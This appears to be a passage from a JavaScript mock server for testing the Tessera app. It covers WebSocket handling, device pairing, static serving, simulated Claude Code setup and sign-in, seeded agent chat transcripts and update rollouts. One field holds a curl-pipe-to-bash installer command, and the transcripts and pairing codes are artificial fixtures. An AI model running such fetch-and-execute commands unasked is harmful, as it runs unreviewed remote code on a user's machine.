    if (this.fragSize > MAX_MESSAGE) return this.fail(1009, 'message too big');
    if (!fin) return;
    const message = this.frags.length === 1 ? this.frags[0] : Buffer.concat(this.frags);
    const op = this.fragOpcode;
    this.fragOpcode = 0; this.frags = []; this.fragSize = 0;
    if (op === 0x1) this.onMessage(message.toString('utf8'));
    else this.send({ id: 0, error: { code: 'bad_request', message: 'binary frames are not supported' } });
  }
  onMessage(raw) {
    let msg;
    try { msg = JSON.parse(raw); } catch { return this.send({ id: 0, error: { code: 'bad_request', message: 'invalid JSON' } }); }
    const id = typeof msg?.id === 'number' ? msg.id : 0;
    const method = msg?.method;
    recordRequest({ kind: 'rpc', method, bytes: Buffer.byteLength(raw), ...(method === 'read_shared_file' && { file: msg.params?.id }) });
    const handler = typeof method === 'string' && Object.hasOwn(handlers, method) ? handlers[method] : null;
    if (!handler) return this.send({ id, error: { code: 'bad_request', message: `unknown method \`${method}\`` } });
    if (!QUIET) log(`ws#${this.id} → ${method}${msg.params?.session_id ? ` ${msg.params.session_id}` : ''}`);
    const params = msg.params && typeof msg.params === 'object' && !Array.isArray(msg.params) ? msg.params : {};
    const fail = (err) => {
      if (err instanceof RpcError) this.send({ id, error: { code: err.code, message: err.message, reason: err.reason } });
      else {
        console.error(`[mock] ${method} failed:`, err);
        this.send({ id, error: { code: 'internal', message: String(err?.message ?? err) } });
      }
    };
    try {
      privateGuard(params, this);
      // Asking for a chat follows it, and so does making it.
      if (/^get_session(_page)?$/.test(method)) this.followed?.add(params.session_id);
      const result = handler(params, this);
      if (/^create_(session|channel)$/.test(method)) this.followed?.add(result.id);
      if (result && typeof result.then === 'function') {
        result.then((r) => this.send({ id, result: r === undefined ? null : privateFilter(method, r, this) }), fail);
        return;
      }
      this.send({ id, result: result === undefined ? null : privateFilter(method, result, this) });
    } catch (err) {
      fail(err);
    }
  }
  send(obj) {
    this.sendRaw(Buffer.from(JSON.stringify(obj)));
  }
  sendRaw(data) {
    if (!this.closeSent) this.writeFrame(0x1, data);
  }
  writeFrame(opcode, payload) {
    if (this.dead || this.socket.destroyed || !this.socket.writable) return;
    const len = payload.length;
    let header;
    if (len < 126) {
      header = Buffer.from([0x80 | opcode, len]);
    } else if (len < 65536) {
      header = Buffer.alloc(4); header[0] = 0x80 | opcode; header[1] = 126; header.writeUInt16BE(len, 2);
    } else {
      header = Buffer.alloc(10); header[0] = 0x80 | opcode; header[1] = 127; header.writeBigUInt64BE(BigInt(len), 2);
    }
    const frame = Buffer.concat([header, payload]);
    if (!state.writes && !this.line) return void this.socket.write(frame);
    // A slow line brings one after the other.
    const line = this.line = (this.line ?? Promise.resolve()).then(() => state.writes && sleep(frame.length * 1000 / state.writes)).then(() => {
      if (this.line === line) this.line = null;
      if (this.socket.writable) this.socket.write(frame);
    });
  }
  close(code = 1000, reason = '') {
    if (this.dead || this.closeSent) return;
    const r = Buffer.from(reason);
    const payload = Buffer.alloc(2 + r.length);
    payload.writeUInt16BE(code, 0);
    r.copy(payload, 2);
    this.writeFrame(0x8, payload);
    this.closeSent = true;
    this.closeTimer = setTimeout(() => this.destroy(), 2000); // client did not answer the close
  }
  fail(code, reason) {
    log(`ws#${this.id} protocol error: ${reason}`);
    this.close(code, reason);
    this.buf = Buffer.alloc(0);
    this.dead = true; // ignore further input; socket is torn down by the close timer or the peer
    clients.delete(this);
    return false;
  }
  destroy() {
    this.socket.destroy();
    this.cleanup();
  }
  cleanup() {
    clearInterval(this.pingTimer);
    clearTimeout(this.closeTimer);
    if (!clients.delete(this) && this.dead) return;
    this.dead = true;
    for (const gone of connGone) gone(this);
    log(`ws#${this.id} closed (${clients.size} open)`);
  }
}

function customHeaders(req) {
  return Object.entries(req.headers)
    .filter(([k]) => k.startsWith('cf-access-') || (k.startsWith('x-') && !k.startsWith('x-forwarded-')))
    .map(([k, v]) => `${k}=${/secret|token|key/i.test(k) ? '***' : v}`)
    .join(' ');
}
function handleUpgrade(req, socket, head) {
  const url = new URL(req.url ?? '/', 'http://localhost');
  // (`through`: another device of a test that still reaches the server while the app can't.)
  if (now() < (state.awayUntil ?? 0) && !url.searchParams.has('through')) return void socket.destroy();
  const reject = (status, body) => {
    socket.end(`HTTP/1.1 ${status}\r\nConnection: close\r\nContent-Type: application/json\r\nContent-Length: ${Buffer.byteLength(body)}\r\n\r\n${body}`, () => socket.destroy());
  };
  socket.on('error', () => {});
  if (url.pathname !== '/api/ws') return reject('404 Not Found', '{"code":"not_found","message":"no such endpoint"}');
  const hdrs = customHeaders(req);
  if (hdrs) log(`ws upgrade custom headers: ${hdrs}`);
  const auth = req.headers.authorization ?? '';
  const token = url.searchParams.get('token') || (auth.toLowerCase().startsWith('bearer ') ? auth.slice(7).trim() : '');
  if (!token.startsWith('tok_') || revokedTokens.has(token)) {
    log(`ws upgrade rejected (${token ? 'bad or revoked token' : 'no token'})`);
    return reject('401 Unauthorized', '{"code":"unauthorized","message":"Missing or invalid device token"}');
  }
  const key = req.headers['sec-websocket-key'];
  if (!key || String(req.headers.upgrade).toLowerCase() !== 'websocket') return reject('400 Bad Request', '{"code":"bad_request","message":"expected a WebSocket upgrade"}');
  if (req.headers['sec-websocket-version'] !== '13') {
    socket.end('HTTP/1.1 426 Upgrade Required\r\nSec-WebSocket-Version: 13\r\nConnection: close\r\nContent-Length: 0\r\n\r\n');
    return;
  }
  const accept = crypto.createHash('sha1').update(key + WS_GUID).digest('base64');
  socket.write(`HTTP/1.1 101 Switching Protocols\r\nUpgrade: websocket\r\nConnection: Upgrade\r\nSec-WebSocket-Accept: ${accept}\r\n\r\n`);
  const mapped = tokenDevices.get(token);
  const deviceId = mapped && state.devices.some((d) => d.id === mapped) ? mapped : 'dev_local';
  const device = state.devices.find((d) => d.id === deviceId);
  if (device) device.last_seen = now();
  const conn = new WsConn(socket, { token, deviceId });
  clients.add(conn);
  log(`ws#${conn.id} open (device ${device?.name ?? deviceId}, ${clients.size} open)`);
  if (head?.length) conn.onData(head);
}

// ─── HTTP ───────────────────────────────────────────────────────────────────
const CORS = { 'Access-Control-Allow-Origin': '*', 'Access-Control-Allow-Headers': '*', 'Access-Control-Allow-Methods': 'GET,POST,OPTIONS' };
const MIME = {
  '.html': 'text/html; charset=utf-8', '.js': 'text/javascript; charset=utf-8', '.mjs': 'text/javascript; charset=utf-8',
  '.css': 'text/css; charset=utf-8', '.svg': 'image/svg+xml', '.png': 'image/png', '.ico': 'image/x-icon',
  '.json': 'application/json; charset=utf-8', '.woff2': 'font/woff2', '.woff': 'font/woff',
  '.webmanifest': 'application/manifest+json', '.txt': 'text/plain; charset=utf-8', '.map': 'application/json; charset=utf-8',
  '.jpg': 'image/jpeg', '.jpeg': 'image/jpeg', '.webp': 'image/webp',
};
function sendJson(res, status, body, extra = {}) {
  const data = JSON.stringify(body);
  res.writeHead(status, { 'Content-Type': 'application/json; charset=utf-8', 'Content-Length': Buffer.byteLength(data), 'Cache-Control': 'no-store', ...CORS, ...extra });
  res.end(data);
}
function readBody(req, limit = 1 << 20) {
  return new Promise((resolve, reject) => {
    const chunks = [];
    let size = 0;
    req.on('data', (c) => {
      size += c.length;
      if (size > limit) { reject(new Error('body too large')); req.destroy(); } else chunks.push(c);
    });
    req.on('end', () => resolve(Buffer.concat(chunks).toString('utf8')));
    req.on('error', reject);
  });
}
async function handlePair(req, res) {
  const hdrs = customHeaders(req);
  if (hdrs) log(`pair custom headers: ${hdrs}`);
  let body;
  try { body = JSON.parse(await readBody(req)); } catch { return sendJson(res, 400, { code: 'bad_request', message: 'Body must be JSON: { code, device_name }' }); }
  const code = String(body?.code ?? '').replace(/\D/g, '');
  const t = now();
  for (const [c, pc] of state.pairingCodes) if (pc.expires_at <= t) state.pairingCodes.delete(c);
  const minted = state.pairingCodes.get(code);
  if (code !== '123456' && code !== '12345678' && !minted) {
    log(`pair rejected (code ${code || '<empty>'})`);
    return sendJson(res, 401, { code: 'unauthorized', message: 'Invalid or expired pairing code' });
  }
  if (minted) state.pairingCodes.delete(code); // single-use
  const device = { id: `dev_${hex(6)}`, name: String(body?.device_name ?? '').trim() || 'Unnamed device', created_at: t, last_seen: t, current: false };
  state.devices.push(device);
  const token = `tok_${hex(24)}`;
  tokenDevices.set(token, device.id);
  log(`paired "${device.name}" as ${device.id}`);
  return sendJson(res, 200, { token, device_id: device.id, server: state.serverInfo });
}
const statFile = (f) => { try { return fs.statSync(f); } catch { return null; } };
function serveStatic(req, res, pathname) {
  const plain = (status, text) => {
    res.writeHead(status, { 'Content-Type': 'text/plain; charset=utf-8', 'Cache-Control': 'no-cache' });
    res.end(text);
  };
  const root = path.resolve(DIST_DIR);
  if (!statFile(root)?.isDirectory()) {
    return plain(404, `Tessera mock server is running, but the UI is not built (${root} not found).\n` +
      'Run `npm run build` in apps/tessera/ui, or use `npm run dev` (Vite proxies /api to this server).\n');
  }
  let rel;
  try { rel = decodeURIComponent(pathname); } catch { return plain(400, 'Bad request\n'); }
  if (rel.includes('\0')) return plain(400, 'Bad request\n');
  let file = path.resolve(root, '.' + path.posix.normalize('/' + rel));
  if (file !== root && !file.startsWith(root + path.sep)) return plain(403, 'Forbidden\n');
  let st = statFile(file);
  if (st?.isDirectory()) { file = path.join(file, 'index.html'); st = statFile(file); }
  if (!st?.isFile()) {
    const ext = path.extname(rel);
    if (ext && ext !== '.html') return plain(404, 'Not found\n');
    file = path.join(root, 'index.html'); // SPA fallback
    st = statFile(file);
    if (!st?.isFile()) return plain(404, 'dist/index.html is missing; run `npm run build`.\n');
  }
  const isIndex = path.basename(file) === 'index.html';
  res.writeHead(200, {
    'Content-Type': MIME[path.extname(file).toLowerCase()] ?? 'application/octet-stream',
    'Content-Length': st.size,
    'Cache-Control': !isIndex && rel.startsWith('/assets/') ? 'public, max-age=31536000, immutable' : 'no-cache',
    // The same policy the real server sends with its web UI (crates/server `csp`),
    // so tests of the built app catch what it forbids (e.g. fetch("data:…")).
    ...(isIndex ? { 'Content-Security-Policy': appCsp(fs.readFileSync(file, 'utf8')) } : {}),
  });
  if (req.method === 'HEAD') return res.end();
  fs.createReadStream(file).on('error', () => res.destroy()).pipe(res);
}
/** crates/server's web UI policy: inline scripts only by hash, no data: fetches. */
function appCsp(html) {
  const hashes = [...html.matchAll(/<script(?![^>]*\bsrc=)[^>]*>([\s\S]*?)<\/script>/g)]
    .map((m) => ` 'sha256-${crypto.createHash('sha256').update(m[1]).digest('base64')}'`).join('');
  return `default-src 'self'; script-src 'self'${hashes}; style-src 'self' 'unsafe-inline'; img-src 'self' data: blob:; font-src 'self' data:; media-src 'self' blob:; connect-src 'self' http: https: ws: wss:; frame-src 'self' http: https:; object-src 'none'; base-uri 'none'; form-action 'none'; frame-ancestors 'none'`;
}
// A subscription's entry says which service it is ("Work" → "ChatGPT (Work)").
const accountLabel = (kind, name) => {
  const service = kind === 'openai_codex' ? 'ChatGPT' : kind === 'claude_code' ? 'Claude' : null;
  return !service || name.toLowerCase().includes(service.toLowerCase()) ? name : `${service} (${name})`;
};
// Another Claude account: its own folder, signed in by the user through Claude Code (`POST /__mock/claude-account
// ?id=…&state=ready|signed_out` plays them signing in; "Check again" then finds it).
const claudeAccountDir = (id) => `/home/ann/.local/share/tessera-claude/${id}`;
function claudeAccountInfo(prov) {
  const run = `CLAUDE_CONFIG_DIR='${claudeAccountDir(prov.id)}' claude auth login`;
  const base = { installed: true, command: '/home/ann/.local/bin/claude', version: '2.1.284', provider: prov.id, sign_in: run };
  if (!prov.authenticated) return { ...base, signed_in: false, api_key: false, hint: `Sign this account in by running \`${run}\` once in a terminal on workshop (as the user Tessera runs as) and logging in with that Claude Pro or Max account. Then press Check again.` };
  return { ...base, signed_in: true, plan: 'pro', account: prov.account ?? 'work@example.com', api_key: false, hint: 'Ready: chats can use this account\'s models, with Tessera\'s notes, whiteboards, memory and other tools built in.' };
}
function markClaudeAccount(prov, ready) {
  prov.authenticated = ready;
  if (ready) prov.account = prov.account ?? 'work@example.com';
  else delete prov.account;
  broadcast({ type: 'providers_changed' });
}

// What `claude_code_status` reports (see POST /__mock/claude-code). The server names
// the computer it runs on in its hints ("workshop" here).
let claudeCodeState = 'missing';
function setClaudeCode(want) {
  claudeCodeState = want;
  state.providers = state.providers.filter((x) => x.id !== 'claude-code');
  if (want !== 'missing') {
    state.providers.push({
      id: 'claude-code', name: 'Claude (your subscription)', kind: 'claude_code', base_url: '',
      authenticated: want !== 'signed_out', auth: 'oauth', ...(want === 'signed_out' ? {} : { account: 'ann@example.com' }),
      models: [
        mkModel('claude-code', 'opus', 'Opus (latest)', 200_000, 64_000, true, true),
        mkModel('claude-code', 'sonnet', 'Sonnet (latest)', 200_000, 64_000, true, true),
        mkModel('claude-code', 'haiku', 'Haiku (latest)', 200_000, 64_000, true, true),
      ],
    });
  }
  broadcast({ type: 'providers_changed' });
  log(`claude code: ${want}`);
}
function claudeCodeInfo() {
  const st = claudeCodeState;
  if (st === 'missing') return { installed: false, signed_in: false, api_key: false, hint: 'Install Claude Code on workshop, the computer running Tessera (https://code.claude.com/docs/en/setup), then sign in by running `claude auth login` once there.' };
  const base = { installed: true, command: '/home/ann/.local/bin/claude', version: '2.1.284' };
  if (st === 'signed_out') return { ...base, signed_in: false, api_key: false, hint: 'Sign in by running `claude auth login` once in a terminal on workshop (as the user Tessera runs as) and logging in with your Claude Pro or Max account. Then press Check again.' };
  if (st === 'api_key') return { ...base, signed_in: true, api_key: true, account: 'ann@example.com', hint: 'Claude Code here is signed in with an API key, so its use is billed per token; run `claude auth login` to use your Pro or Max plan instead.' };
  return { ...base, signed_in: true, plan: 'max', account: 'ann@example.com', api_key: false, hint: 'Ready: chats can use a “Claude (your subscription)” model, with Tessera\'s notes, whiteboards, memory and other tools built in.' };
}

// `claude_setup` (engine/claude_setup.rs): the installer and `claude auth login` in a small terminal of
// the asking device's, whether terminals are on or not. `POST /__mock/claude-setup?mode=…&install=…&blocked=…&old=1&
// ends_at=…&version=…` says how the next one goes: the sign-in `well` (the code is `made-up#code`), `asks` (a question
// first), `plain` (the address as text, broken by the program), `offline`, `at-once` (the browser on the server did it)
// or `hangs`; the installer `well`, `fails` or `slow` (until `go=1`). `old=1` is a server from before it.
// `guard=office-pc` is a server on a Windows of that name where Tessera Guard is missing, `guard=` puts it there.
let claudeSetup;
function resetClaudeSetup() {
  claudeSetup = { mode: 'well', install: 'well', blocked: '', old: false, ends_at: 0, too_old: false, go: false, run: null, ran: [], guard: '' };
}
/** guard/mod.rs `NEEDED`: what the agent is told on Windows without Tessera Guard. */
const GUARD_NEEDED = "it wasn't run: commands and desktop control on Windows need Tessera Guard, which keeps your Stop where agents' programs can't undo it without your approval: install it in the Tessera app (Settings → Devices → This computer) or with `tessera guard install`; Windows asks an administrator once";
/** A Windows that hasn't let AI run programs: every command is refused, and the answer says so. */
async function scenarioRefusedByWindows(t) {
  const no = (command) => ({ name: 'bash', args: { command }, exec: { duration: 60, is_error: true, text: `Failed to start shell: ${GUARD_NEEDED}` } });
  await t.step({ text: "I'll look at what is there first.", calls: [no('ls ~/Downloads')] });
  await t.step({ calls: [no('dir "%USERPROFILE%\\Downloads"')] });
  await t.step({ text: "I couldn't look into your downloads: Windows didn't let me run a command on this computer." });
}
const CLAUDE_PAGE = 'https://claude.ai/oauth/authorize?code=true&client_id=made-up-for-tests&response_type=code&redirect_uri=https%3A%2F%2Fplatform.claude.com%2Foauth%2Fcode%2Fcallback&scope=user%3Aprofile+user%3Ainference&code_challenge=not-a-real-challenge&code_challenge_method=S256&state=not-a-real-state';
function claudeSetupInfo(info, conn) {
  if (claudeSetup.old) return info;
  const next = !info.installed ? 'install' : info.signed_in && !info.api_key ? undefined : claudeSetup.too_old ? 'update' : 'sign_in';
  const run = claudeSetup.run;
  const t = run && termState().terms.get(run.terminal);
  return {
    ...info,
    ...(next ? { next, by_hand: next === 'sign_in' ? (info.sign_in ?? 'claude auth login') : 'curl -fsSL https://claude.ai/install.sh | bash' } : {}),
    ...(next && claudeSetup.blocked ? { blocked: claudeSetup.blocked } : {}),
    ...(claudeSetup.guard ? { needs_guard: claudeSetup.guard, ...(next && !claudeSetup.blocked ? { blocked: `Windows has to let AI run programs on ${claudeSetup.guard} once. Open Tessera there, go to Settings → Devices → This computer and choose Install Tessera Guard.` } : {}) } : {}),
    ...(t && t.owner === conn?.deviceId && run.provider === info.provider ? { running: { step: run.step, terminal: run.terminal } } : {}),
    ...(info.signed_in && claudeSetup.ends_at ? { ends_at: claudeSetup.ends_at } : {}),
  };
}
function claudeSetupStart(p, conn) {
  if (claudeSetup.old) throw badRequest('unknown method claude_setup');
  if (!conn?.deviceId) throw new RpcError('unauthorized', 'only one of your paired devices can do this');
  const step = oneOf(p.step, ['install', 'update', 'sign_in'], 'step');
  const provider = p.provider || 'claude-code';
  if (claudeSetup.blocked) throw badRequest(claudeSetup.blocked);
  const T = termState();
  for (const t of [...T.terms.values()]) if (t.setup) termEnd(t, null, t.owner === conn.deviceId ? 'started again' : 'continued on another device');
  const id = `claude-${hex(16)}`;
  const t = {
    id, owner: conn.deviceId, conn, lastConn: conn, machine: null, place: 'workshop', sandboxed: false, started_at: now(),
    cols: Number(p.cols) || 60, rows: Number(p.rows) || 12, produced: 0, acked: 0, max_unacked: 0,
    kept: Buffer.alloc(0), line: '', inputs: [], flood: 0, setup: { step, provider, asked: false },
  };
  T.terms.set(id, t);
  claudeSetup.run = { step, provider, terminal: id };
  claudeSetup.ran.push(`${step} ${provider}`);
  setTimeout(() => claudeSetupSays(t), 5);
  return termInfo(t);
}
const claudeAsksCode = (t) => termEmit(t, 'Paste code here if prompted > ');
function claudeShowsPage(t) {
  termEmit(t, 'Opening browser to sign in…\r\n');
  // An older Claude Code prints the address as text and breaks it itself at the terminal's edge.
  const plain = () => `If the browser didn't open, visit:\r\n${CLAUDE_PAGE.match(new RegExp(`.{1,${t.cols}}`, 'g')).join('\r\n')}\r\n\r\n`;
  termEmit(t, claudeSetup.mode === 'plain' ? plain() : `If the browser didn't open, visit:\r\n\x1b]8;;${CLAUDE_PAGE}\x07\x1b[34mhttps://claude.ai/oauth/authorize\x1b[39m\x1b]8;;\x07\r\n\r\n`);
  claudeAsksCode(t);
}
function claudeSetupSays(t) {
  const live = () => termState().terms.has(t.id);
  if (!live()) return;
  if (t.setup.step !== 'sign_in') {
    if (!t.setup.asked) termEmit(t, 'Setting up Claude Code...\r\n');
    t.setup.asked = true;
    if (claudeSetup.install === 'fails') return termEmit(t, 'curl: (6) Could not resolve host: claude.ai\r\n'), termEnd(t, 6, 'exited with code 6');
    if (claudeSetup.install === 'slow' && !claudeSetup.go) return setTimeout(() => claudeSetupSays(t), 50);
    termEmit(t, '\r\n\x1b[32m✔\x1b[0m Claude Code successfully installed!\r\n\r\n  Version: 2.1.300\r\n  Location: ~/.local/bin/claude\r\n');
    claudeSetup.too_old = false;
    if (claudeCodeState === 'missing') setClaudeCode('signed_out');
    return termEnd(t, 0, 'exited with code 0');
  }
  if (claudeSetup.mode === 'offline') return termEmit(t, 'Login failed: could not reach claude.ai. Check your internet connection.\r\n'), termEnd(t, 1, 'exited with code 1');
  if (claudeSetup.mode === 'hangs') return termEmit(t, 'Opening browser to sign in…\r\n');
  if (claudeSetup.mode === 'at-once') return claudeShowsPage(t), setTimeout(() => live() && claudeSignedIn(t), 400);
  if (claudeSetup.mode === 'asks') return termEmit(t, 'Which organization do you want to use?\r\n\x1b[36m❯ 1. Example Studio\x1b[0m\r\n  2. Example Work\r\n');
  t.setup.asked = true;
  claudeShowsPage(t);
}
function claudeSignedIn(t) {
  termEmit(t, '\r\nLogin successful.\r\n');
  const prov = state.providers.find((x) => x.id === t.setup.provider);
  if (t.setup.provider !== 'claude-code') (state.claudeAccountsReady ??= new Set()).add(t.setup.provider), markClaudeAccount(prov, true);
  else setClaudeCode('ready');
  termEnd(t, 0, 'exited with code 0');
}
function claudeSetupTyped(t, data) {
  t.inputs.push(data);
  if (t.setup.step !== 'sign_in' || claudeSetup.mode === 'hangs') return;
  for (const c of data.replace(/\x1b\[20[01]~/g, '').match(/\x1b\[[A-D]|[\s\S]/g) ?? []) {
    if (!termState().terms.has(t.id)) return;
    if (c === '\x03') return termEnd(t, 130, 'exited with code 130');
    if (c === '\x7f') { t.line = t.line.slice(0, -1); termEmit(t, '\b \b'); continue; }
    if (c.startsWith('\x1b')) continue;
    if (c !== '\r') { t.line += c; termEmit(t, c); continue; }
    termEmit(t, '\r\n');
    const said = t.line;
    t.line = '';
    if (!t.setup.asked) { t.setup.asked = true; claudeShowsPage(t); continue; }
    if (said === 'made-up#code') return claudeSignedIn(t);
    if (said === 'stop') return termEmit(t, 'Login failed: this account has no plan that includes Claude Code.\r\n'), termEnd(t, 1, 'exited with code 1');
    if (said) termEmit(t, "That doesn't look like the full code. Copy all of it, including the # in the middle.\r\n");
    claudeAsksCode(t);
  }
}

// A chat run by the user's own Claude Code. Tessera's tools reached it over the bridge, so
// they are stored (and shown) under their own names — `bash` with a stored credential, `note`, `notify` —
// beside Claude Code's own subagents: an older `Task` (its `details.subagent` card only) and an `Agent` whose
// subagent has a session of its own (`parent_call`), shown like Tessera's subagents.
const CLAUDE_CHAT_ID = 'ses_cc4b2e81d9f3';
const CLAUDE_HELPER_ID = 'ses_cc9d1f60a7e2';
function seedClaudeCodeChat({ today, began, S }) {
  const claude = { provider: 'claude-code', model: 'sonnet' };
  const h0 = began(65 * MIN, 12_000); // its helper
  return [
    S({
      id: CLAUDE_CHAT_ID, title: 'Weekly server check', model: claude, created: today(70 * MIN), updated: today(64 * MIN),
      items: [
        U('Check the server: look at the NAS, have the logs read, write it up as a note and ping me when it is done.'),
        A("I'll check the NAS with your stored login first.", CALL('toolu_cc01', 'bash', { command: 'curl -s -u "admin:$NAS_PASSWORD" https://nas.lan/api/health' })),
        R('toolu_cc01', 'bash', '{"status":"ok","disks":4,"degraded":0,"temp_c":38}\n[exit 0 · 0.4s]', { details: { exit_code: 0 } }),
        A('The NAS is healthy. A subagent can read the logs meanwhile.', CALL('toolu_cc02', 'Task', { description: 'Review the NAS logs', prompt: 'Read the NAS logs from the last week and list warnings and errors with their times.', subagent_type: 'Explore' })),
        R('toolu_cc02', 'Task', 'Two warnings in the last week:\n- Tue 03:12 SMART: disk 3 reallocated sectors 8 → 12\n- Thu 22:40 scrub took 4 h 10 min (usually 3 h)', { details: { subagent: { type: 'Explore', description: 'Review the NAS logs', background: false, tool_uses: 6, tokens: 18200, duration_ms: 42000, status: 'completed' } } }),
        A('Writing it up.', CALL('toolu_cc03', 'note', { action: 'create', title: 'Weekly server check', content: '# Weekly server check\n\n- NAS: ok, 4 disks, 38 °C\n- Disk 3: reallocated sectors 8 → 12 (watch it)\n- Scrub slower than usual' })),
        R('toolu_cc03', 'note', 'Created note nt_cc7h2k9d "Weekly server check" (version 1).'),
        A(CALL('toolu_cc04', 'notify', { title: 'Weekly server check done', body: 'NAS ok; disk 3 is worth watching.' })),
        R('toolu_cc04', 'notify', 'Sent to your devices.', { details: { notification: 41 } }),
        A('One more check: the backups.', CALL('toolu_cc05', 'Agent', { description: 'Check the backups', prompt: "Check that last night's backups finished and say how big they were.", subagent_type: 'general-purpose' })),
        R('toolu_cc05', 'Agent', "Last night's backup finished at 02:14: 38 GB, no errors.", { details: {
          subagent: { type: 'general-purpose', description: 'Check the backups', background: false, tool_uses: 1, tokens: 5200, duration_ms: 9000, status: 'completed' },
          subagents: [{ name: 'Check the backups', session_id: CLAUDE_HELPER_ID, background: false }],
        } }),
        A('Done. The NAS is fine; disk 3 has a few more reallocated sectors than last week, so it is in the note as one to watch. Last night\'s backup finished (38 GB). I sent you a notification.'),
        // Claude Stop additionalContext has no preceding harness user entry.
        { ...A('✓'), author: 'harness:completion' },
        { ...A('Done ✓'), author: 'harness:completion' },
      ],
    }),
    S({
      id: CLAUDE_HELPER_ID, title: '↳ Check the backups', kind: 'subagent', parent_id: CLAUDE_CHAT_ID, parent_call: 'toolu_cc05', helper_owner: 'claude_code', role: 'general-purpose',
      model: claude, created: h0, updated: h0 + 12_000,
      items: [
        U("Check that last night's backups finished and say how big they were."),
        A('Reading the backup log.', CALL('toolu_cch1', 'Bash', { command: 'tail -n 20 /var/log/backup.log', description: 'Read the backup log' })),
        R('toolu_cch1', 'Bash', '02:14 backup finished · 38 GB · 0 errors'),
        A("Last night's backup finished at 02:14: 38 GB, no errors."),
        { ...A('✓'), author: 'harness:completion' },
      ],
    }),
  ];
}
// Test-only metadata, never request bodies or picture bytes. Bounded across long suites.
const requestLog = [];
let requestNumber = 0;
function recordRequest(entry) {
  requestLog.push({ id: ++requestNumber, ...entry });
  if (requestLog.length > 512) requestLog.shift();
}
// ─── UPDATES ────────────────────────────────────────────────────────────────
const RELEASE = (r) => ({
  date: '2026-12-24', page: `https://github.com/KC-ctrl095/Tessera/releases/tag/v${r.version}`, manifest: `{"version":"${r.version}"}`, signature: 'bW9jaw==',
  notes: ['Tessera updates itself: one press here, and every computer follows.', 'Chats open faster on a phone.', 'A new version says what is new in it.'],
  sizes: { 'linux-x86_64-cli': 31_400_000, 'linux-x86_64-desktop': 12_600_000, 'windows-x86_64-desktop': 58_200_000, 'android-arm64': 44_800_000 }, ...r,
});
const newerThan = (a, b) => { const x = a.split('.').map(Number), y = b.split('.').map(Number); return (x[0] - y[0] || x[1] - y[1] || x[2] - y[2]) > 0; };
/** A field of its own, not in resetState: a story that runs is told by `run` that it is over. */
const updatesHere = () => (state.updates ??= {
  run: {}, story: {}, status: { platform: 'linux-x86_64-cli', latest: RELEASE({ version: VERSION }), checked_at: now() - 5 * MIN, check: true, auto: false, way: { type: 'itself' }, computers: [] },
});
function updateStatus() {
  const u = updatesHere();
  if (u.old) throw badRequest('unknown method `get_updates`');
  const current = state.serverInfo.version;
  return clone({ current, available: !!u.status.latest && newerThan(u.status.latest.version, current), ...u.status });
}
function updatesChanged() {
  const status = updateStatus();
  broadcast({ type: 'updates_changed', status });
  return status;
}
function applyUpdates(p) {
  const u = updatesHere();
  for (const k of ['old', 'refuse', 'finds', 'story']) if (k in p) u[k] = p[k] ?? (k === 'story' ? {} : null);
  for (const [k, v] of Object.entries(p.status ?? {})) {
    if (k === 'current') state.serverInfo.version = v;
    else if (v === null) delete u.status[k];
    else u.status[k] = k === 'latest' ? RELEASE(v) : v;
  }
}
async function updateStory(computers) {
  const u = updatesHere(), s = u.status, { run, story } = u, over = () => state.updates?.run !== run;
  const version = s.latest.version, from = state.serverInfo.version;
  const at = (stage, more = {}) => { s.step = { version, stage, since: now(), ...more }; updatesChanged(); };
  const steps = 10;
  for (let i = 0; i <= steps; i++) {
    at('downloading', { percent: i * 10 });
    if (story.stops === 'downloading' && i === 4) return;
    await sleep((story.download ?? 1500) / steps);
    if (over()) return;
  }
  at('waiting');
  if (story.stops === 'waiting') return;
  await sleep(story.wait ?? 600);
  if (over()) return;
  at('restarting');
  await sleep(120);
  if (over()) return;
  // Gone for a moment, for everybody.
  const away = story.away ?? 2500;
  state.awayUntil = now() + away;
  for (const c of [...clients]) c.destroy();
  if (story.stops === 'restarting') return;
  await sleep(away);
  if (over()) return;
  delete s.step;
  if (story.fails) { s.last = { version, from, at: now(), ok: false, message: story.fails }; return void updatesChanged(); }
  state.serverInfo.version = version;
  updatesChanged();
  // It counts once it has run for a while; then the others follow.
  await sleep(story.heal ?? 800);
  if (over()) return;
  s.last = { version, from, at: now(), ok: true, message: '' };
  updatesChanged();
  if (computers) for (const c of s.computers.filter((c) => c.state === 'ready')) await updateComputerStory(c);
}
/** A web browser's page comes from whoever serves the address: it installs nothing (engine/terminals.rs `shell_right`). */
function updatesFromBrowser(conn) {
  if (termFromBrowser(conn)) throw new RpcError('unauthorized', 'New versions are installed from the Tessera app, not from a web browser.');
}
async function updateComputerStory(c) {
  const { run, story, status: s } = updatesHere(), over = () => state.updates?.run !== run;
  for (const percent of [0, 30, 60, 100]) {
    Object.assign(c, { state: 'updating', percent });
    updatesChanged();
    await sleep((story.computer ?? 1200) / 4);
    if (over()) return;
  }
  delete c.percent;
  Object.assign(c, { state: 'current', version: s.latest.version });
  updatesChanged();
}

async function handleHttp(req, res) {
  const url = new URL(req.url ?? '/', 'http://localhost');
  const p = url.pathname;
  if (p === '/__mock/requests') return sendJson(res, 200, requestLog);
  if (!p.startsWith('/__mock/')) recordRequest({ kind: 'http', method: req.method, path: p, bytes: Number(req.headers['content-length'] ?? 0) });
  const isApi = p.startsWith('/api/') || p.startsWith('/__mock/');
  // A visual's try on the page's own address (through the app's proxy): recorded like /__mock/probe.
  if (url.searchParams.has('__probe')) state.probes.push({ method: req.method, query: url.search, path: p, dest: req.headers['sec-fetch-dest'] ?? null, at: now() });
  if (isApi && req.method === 'OPTIONS') {
    const asked = req.headers['access-control-request-headers'];
    res.writeHead(204, { ...CORS, 'Access-Control-Allow-Headers': asked ? `*, ${asked}` : '*', 'Access-Control-Max-Age': '600' });
    return res.end();
  }
  if (p === '/api/health' && (req.method === 'GET' || req.method === 'HEAD')) return sendJson(res, 200, { name: 'tessera', version: VERSION, protocol: 1 });
  if (p === '/api/pair') return req.method === 'POST' ? handlePair(req, res) : sendJson(res, 405, { code: 'bad_request', message: 'Use POST' });
  if (p === '/api/ws' && revokedTokens.has(url.searchParams.get('token'))) { // as the real one says it
    res.writeHead(401, { 'Content-Type': 'text/plain; charset=utf-8', ...CORS });
    return res.end('invalid or revoked token');
  }
  if (p === '/api/ws') return sendJson(res, 426, { code: 'bad_request', message: 'Expected a WebSocket upgrade' }, { Upgrade: 'websocket' });
  if (p === '/__mock/ahead' && req.method === 'POST') return sendJson(res, 200, { ahead: (ahead = Number(url.searchParams.get('ms')) || 0) });
  if (p === '/__mock/drop' && req.method === 'POST') {
    const hard = url.searchParams.has('hard');
